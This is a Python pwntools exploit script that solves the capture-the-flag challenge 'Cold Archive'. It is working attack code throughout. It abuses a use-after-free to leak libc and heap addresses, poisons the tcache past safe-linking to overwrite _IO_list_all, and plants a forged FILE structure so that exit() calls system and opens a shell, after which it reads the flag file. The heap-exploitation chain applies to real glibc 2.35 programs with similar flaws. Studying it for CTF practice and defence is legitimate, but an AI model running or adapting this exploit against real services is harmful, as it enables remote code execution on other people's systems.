#!/usr/bin/env python3
"""Solution for pwn-cold-archive ("Cold Archive").

The ingest daemon frees a blob on purge but keeps the slot's pointer and
length, and "purged" slots stay readable and writable. That is a textbook
use-after-free over glibc 2.35: no tcache key check on the read/write path,
no __free_hook any more (removed in 2.34), so the chain has to go through
libio.

kill chain
    1. two 0x500 blobs -> unsorted bin -> fd/bk leak (libc + heap)
    2. carve a 0x30 chunk at a known address, purge it, use the UAF write to
       poison its tcache fd (safe-linking: target ^ (chunk >> 12))
    3. two ingests at that size: the second one lands on _IO_list_all
    4. write a fake FILE into a known heap chunk, point _IO_list_all at it
    5. quit -> exit() -> _IO_flush_all_lockp -> _IO_wfile_overflow ->
       _IO_wdoallocbuf -> _IO_WDOALLOCATE(fp) == system(fp)
"""
import argparse
import re
import sys

from pwn import ELF, context, log, p64, remote, u64

HERE = __import__("pathlib").Path(__file__).resolve().parent.parent
context.log_level = "info"
context.arch = "amd64"

# offsets for the shipped libc (Ubuntu 22.04, glibc 2.35-0ubuntu3.19)
OFF_UNSORTED = 0x21ACE0      # main_arena + 0x60 (verified with probe_arena.c)
OFF_SYSTEM = 0x50D00
OFF_STDOUT = 0x21B780
OFF_IO_LIST_ALL = 0x21B680
OFF_WFILE_JUMPS = 0x2170C0


class Chal:
    def __init__(self, host, port):
        self.io = remote(host, port)
        self.slots = 0
        self.io.recvuntil(b"> ")

    def ingest(self, size, data):
        assert len(data) <= size
        self.io.sendline(b"1")
        self.io.sendlineafter(b"size> ", str(size).encode())
        # fread() wants exactly `size` bytes before it returns
        self.io.sendafter(b"data> ", data.ljust(size, b"\x00") + b"\n")
        self.io.recvuntil(b"> ")
        idx = self.slots
        self.slots += 1
        return idx

    def show(self, idx, length):
        self.io.sendline(b"2")
        self.io.sendlineafter(b"slot> ", str(idx).encode())
        self.io.recvuntil(b"bytes):\n")
        data = self.io.recvn(length)
        self.io.recvuntil(b"\n")
        self.io.recvuntil(b"> ")
        return data

    def amend(self, idx, data):
        self.io.sendline(b"3")
        self.io.sendlineafter(b"slot> ", str(idx).encode())
        # fread() takes exactly `len` bytes; the newline feeds flush_in()
        self.io.sendafter(b"data> ", data + b"\n")
        self.io.recvuntil(b"> ")

    def purge(self, idx):
        self.io.sendline(b"4")
        self.io.sendlineafter(b"slot> ", str(idx).encode())
        self.io.recvuntil(b"purged")
        self.io.recvuntil(b"> ")

    def quit(self):
        self.io.sendline(b"5")


def build_fake_file(z, libc):
    """Fake _IO_FILE at `z`, wide data at z+0xe0, wide vtable at z+0x1d0."""
    buf = bytearray(0x2F0)
    w = z + 0xE0
    v = z + 0x1D0

    def put(off, val):
        buf[off:off + 8] = p64(val)

    buf[0:4] = b" sh\x00"          # _flags *and* the command system() runs
    put(0x20, 0)                   # _IO_write_base
    put(0x28, 1)                   # _IO_write_ptr  (must be > write_base)
    put(0x68, 0)                   # _chain = NULL, ends the flush walk
    put(0x88, z + 0x180)           # _lock -> zeroed scratch inside our chunk
    put(0xA0, w)                   # _wide_data
    put(0xC0, 0)                   # _mode = 0 -> narrow overflow path
    put(0xD8, libc + OFF_WFILE_JUMPS)   # struct _IO_FILE_plus.vtable

    put(0xE0 + 0x30, 0)            # wide->_IO_buf_base = NULL
    put(0xE0 + 0xE0, v)            # wide->_wide_vtable
    put(0x1D0 + 0x68, libc + OFF_SYSTEM)   # __doallocate
    return bytes(buf)


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=1337)
    ap.add_argument("--offset", type=lambda x: int(x, 0), default=OFF_UNSORTED)
    args = ap.parse_args()

    c = Chal(args.host, args.port)

    # ---- 1. leaks ------------------------------------------------------
    # Layout, all in one contiguous run so every address is arithmetic:
    #   A(0x500) Q(0x30) S(0x30) R(0x30) G(0x500) H(0x30)
    # A and G end up in the unsorted bin, and neither is adjacent to the
    # other, so free() leaves both intact instead of consolidating.
    a = c.ingest(0x4F0, b"A" * 0x10)     # 0
    q = c.ingest(0x20, b"Q" * 0x10)      # 1
    s_ = c.ingest(0x20, b"S" * 0x10)     # 2
    r = c.ingest(0x20, b"R" * 0x10)      # 3
    g = c.ingest(0x4F0, b"G" * 0x10)     # 4
    c.ingest(0x20, b"H" * 0x10)          # 5  guard against the top chunk

    c.purge(a)
    c.purge(g)

    leak = c.show(a, 0x4F0)
    libc_leak = u64(leak[0:8])           # A->fd = main_arena + 0x60
    g_user = u64(leak[8:16])             # A->bk = &G->fd

    libc = libc_leak - args.offset
    # The bin stores chunk pointers, so the leak is G's chunk header, not the
    # user pointer it hands back: everything is 0x10 above what we read.
    a_chunk = g_user - 0x5A0
    g_chunk = g_user
    if libc & 0xF:
        log.failure(f"libc base is not aligned: {libc:#x}")
        return 1
    if a_chunk & 0xF:
        log.failure(f"heap layout is not what we expected: {a_chunk:#x}")
        return 1

    s_user = a_chunk + 0x540
    z_user = g_chunk + 0x10              # first 0x500 chunk out of unsorted
    log.success(f"libc     = {libc:#x}")
    log.info(f"A chunk {a_chunk:#x}  S {s_user:#x}  fake FILE {z_user:#x}")

    # ---- 2. tcache poisoning ------------------------------------------
    # The bin needs two entries: the first ingest pops the head, the second
    # follows the poisoned ->next. One free is not enough (count would hit 0).
    c.purge(s_)
    c.purge(r)                           # R is now the tcache head
    r_user = a_chunk + 0x570
    target = libc + OFF_IO_LIST_ALL      # 16-aligned, tcache_get checks that
    c.amend(r, p64(target ^ (r_user >> 12)).ljust(0x20, b"\x00"))

    # ---- 3. _IO_list_all -> our fake FILE ------------------------------
    c.ingest(0x20, b"X" * 0x10)          # returns R
    c.ingest(0x20, p64(z_user).ljust(0x20, b"\x00"))   # lands on _IO_list_all

    z = c.ingest(0x2F0, b"Z" * 0x10)     # 0x500 chunk carved from the bin
    c.amend(z, build_fake_file(z_user, libc))

    # ---- 4. let exit() walk the list -----------------------------------
    log.info("triggering _IO_flush_all_lockp")
    c.quit()

    c.io.sendline(b"echo PWNED; id; cat /flag")
    out = c.io.recvrepeat(3).decode("latin-1")
    print(out)
    flag = re.search(r"rectf26\{[^}]+\}", out)
    if not flag:
        log.failure("no flag in output")
        return 1
    print(flag.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
